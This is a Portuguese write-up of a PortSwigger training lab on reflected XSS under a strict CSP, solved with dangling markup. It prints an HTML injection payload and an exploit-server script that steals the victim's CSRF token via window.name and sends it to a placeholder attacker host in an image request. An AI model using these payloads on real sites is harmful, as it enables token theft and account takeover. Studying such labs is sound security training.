# Lab 29 — Reflected XSS protected by very strict CSP, with dangling markup attack

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-very-strict-csp-with-dangling-markup-attack  
**Categoria:** XSS

## Objetivo
Roubar o token CSRF da vítima usando dangling markup e usá-lo para alterar o email para `hacker@evil-user.net`.

## Vulnerabilidade
Existe XSS refletido mas a CSP é extremamente restritiva — bloqueia todos os scripts (inline e externos). Não é possível executar JavaScript via XSS. Porém, é possível injetar HTML. O input é refletido em uma página que também contém um token CSRF em um formulário. Usando "dangling markup" (marcação pendente), um atributo aberto captura conteúdo da página — incluindo o token CSRF — e o exfiltra via requisição de recurso.

## Passos para resolver
1. Identifique que CSP bloqueia todos os scripts
2. Veja que o input é refletido no campo `email` e a página contém um token CSRF
3. Injete o payload de dangling markup no parâmetro `email`
4. Configure o exploit server para receber o token e depois realizar a alteração de email

## Payload
**Payload de injeção (parâmetro email):**
```
"><a href="https://EXPLOIT-SERVER.exploit-server.net/steal">Clique aqui para atualizar seu e-mail</a><base target='
```

**Payload completo para o exploit server:**
```html
<script>
if(window.name) {
  new Image().src='https://EXPLOIT-SERVER.exploit-server.net/steal?token='+encodeURIComponent(window.name);
} else {
  location = 'https://[LAB-ID].web-security-academy.net/my-account?email=%22%3E%3Ca%20href%3D%22https%3A%2F%2FEXPLOIT-SERVER%2Fexploit%22%3EClique%3C%2Fa%3E%3Cbase%20target%3D%27';
}
</script>
```

## Por que funciona
O `<base target='` abre uma aspa que "captura" todo o HTML seguinte até encontrar a próxima aspa no documento — incluindo o token CSRF do formulário. O `<a href>` injetado serve como isco para a vítima clicar. Quando ela clica, o link abre uma nova janela/aba cujo `target` (nome da janela) contém todo o HTML capturado, incluindo o token CSRF. O exploit server lê `window.name` (que contém o token) e o exfiltra via requisição de imagem. Com o token CSRF em mãos, o atacante pode realizar a alteração de email da vítima autenticado.
